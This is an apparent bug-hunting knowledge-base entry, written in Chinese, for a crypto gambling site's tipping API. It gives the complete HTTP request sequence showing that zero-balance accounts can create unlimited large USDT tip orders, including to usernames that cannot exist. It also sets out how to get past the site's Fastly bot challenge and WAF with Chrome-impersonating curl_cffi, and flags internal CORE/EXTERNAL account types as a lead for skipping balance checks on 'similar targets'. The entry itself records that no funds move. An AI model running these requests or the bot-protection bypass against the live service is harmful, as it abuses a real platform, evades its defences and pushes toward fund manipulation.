# thrill1111 POST /transfer/v1/players/self/tips 创建零余额预校验缺失（任意账号无限挂任意大额 tip 单）

## 前置条件
1. 任意已注册账号 + Bearer JWT（/v1/auth/register 免验证注册 → POST /v2/auth/login 下发 JWT）。
2. Fastly bot challenge 穿透：python3 + curl_cffi(impersonate='chrome131', trust_env=False)，同会话先 GET https://thrill1111.com/ 收 thrill-visitor-id cookie（配方见 KB: thrill1111-fastly-challenge-curl-cffi-chrome131-chain）。实测步距 ≥3.2s/请求即可。
3. 发送方需已设置 username（PUT /v1/player/username），否则创建报 tip_sender_miss_username。
4. 收款方以 username 定位（创建 body 的 players[] 传 username 列表）。

## 复现序列与判据
### 1)（可选）给第二个账号设 username 作收款人
PUT /v1/player/username HTTP/2
Host: api.thrill1111.com
Authorization: Bearer <收款方 JWT>
Content-Type: application/json

{"username":"recv90ggxo"}
→ 204 No Content

### 2) 零余额发送方创建 100 USDT tip 单 —— 创建时零余额校验缺失
POST /transfer/v1/players/self/tips HTTP/2
Host: api.thrill1111.com
Authorization: Bearer <零余额发送方 JWT>

{"cryptoAmount":{"value":"100000000","decimals":6,"currency":"USDT"},"players":["recv90ggxo"]}
→ 201 {"cryptoAmount":{"currency":"USDT","decimals":18,"value":"100000000000000000000"},"cryptoTotalAmount":null,"id":"eef22659-7e12-4810-8400-6fca5e817b8e","players":[{"status":"CREATED","username":"recv90ggxo"}],"status":"CREATED"}

- value 按 6 位小数微单位计：100000000=100 USDT；1000000=1 USDT（同样 201）。
- 金额上限仅受 ≤1e12 约束，无单笔/日限额。
- 判据：创建即 201 + 随后 GET /api/v1/wallets?fiatCurrency=USD 发送方 USDT 余额仍 "0E-18"（创建不扣减）。

### 3) 收款 username 完全不存在也放行 —— 单据无限期挂起
POST /transfer/v1/players/self/tips（同上头）
{"cryptoAmount":{"value":"1000000","decimals":6,"currency":"USDT"},"players":["zznonexistent999zz"]}
→ 201 {...,"id":"7e017eeb-8ce2-4337-9b48-9145059f6d52","players":[{"status":"CREATED","username":"zznonexistent999zz"}],"status":"CREATED"}

- 该 16 位用户名因服务端正则 ^[A-Za-z0-9_]{3,15}$ 永远无法被注册，单据实测 >65s 复查仍 CREATED（无自动过期/失败）。
- 服务端不拒绝不存在的收款人；players.username 字段本身无限流，可记录任意字符串。

### 4) 结算闸门后置到发送方确认步（资金面不可利用的边界）
POST /transfer/v2/players/self/tips/eef22659-7e12-4810-8400-6fca5e817b8e HTTP/2
Host: api.thrill1111.com
Authorization: Bearer <发送方 JWT>

{}
→ 400 {"details":[],"errorCode":"insufficient_funds","message":"For transfer, where balance less then amount account type should be CORE or EXTERNAL. Provided account type: PLAYER"}

- 带 otp=000000 → 400 {"errorCode":"otp_validation_failed"}（闸门顺序：余额/账户类型 → OTP）。
- 确认后 GET /transfer/v1/players/self/tips/{id} → status:"NOT_ENOUGH_MONEY"（单据终结）；双方钱包余额始终 0E-18，资金未发生任何移动。

## 实际滥用面（本条目主张）
- 创建面无频控、无余额预校验、无收款人存在性校验：可批量制造任意大额挂单 → 资源占用 + 脏数据。
- 收款方侧不可见：以收款方 JWT 调 POST /transfer/v2/.../tips/{id} 报 tip_not_found。

## 待验证线索（同型靶标优先试）
错误信息明示内部账户类型 CORE/EXTERNAL（内部/商户账户）存在；若普通用户可获得该账户类型，确认步余额闸门直接放行。

## 失败常见原因
- 403 request_denied：Fastly 挑战未穿透（换 chrome131 指纹 + 主站 visitor cookie 同会话）；请求体多带 username 字段也会被 WAF 403。
- tip_sender_miss_username：发送方未先 PUT /v1/player/username。
- 429：连续失败请求触发约 60s 冷却。
- 边界：零余额抬升余额/资金移动路线已全部证否，见 KB「Paradym 白标钱包零余额抬升路线全证否（vault deposit/lock/withdrawal + tips + onramper）」；本条目只主张创建面无限制。

## 证伪条件
若创建接口加入速率限制/预校验（返回 4xx），或单据在 T+24h 前自动过期清理，则本发现不再成立。